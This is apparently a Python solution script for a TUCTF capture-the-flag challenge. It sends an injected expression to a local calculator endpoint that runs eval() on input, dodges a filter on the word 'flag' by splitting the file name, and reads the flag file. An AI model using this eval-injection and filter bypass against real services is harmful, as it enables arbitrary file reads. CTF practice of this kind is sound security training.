#!/usr/bin/env python3
"""Solution: the server runs eval() on user input; the filter only blocks the
word 'flag', so build the file name from two pieces."""
import sys, re, urllib.request, urllib.parse
port = sys.argv[1] if len(sys.argv) > 1 else "8001"
expr = "open('fl'+'ag.txt').read()"
data = urllib.parse.urlencode({"expr": expr}).encode()
html = urllib.request.urlopen("http://127.0.0.1:%s/calc" % port, data).read().decode()
print(re.search(r"TUCTF\{[^}]*\}", html).group(0))
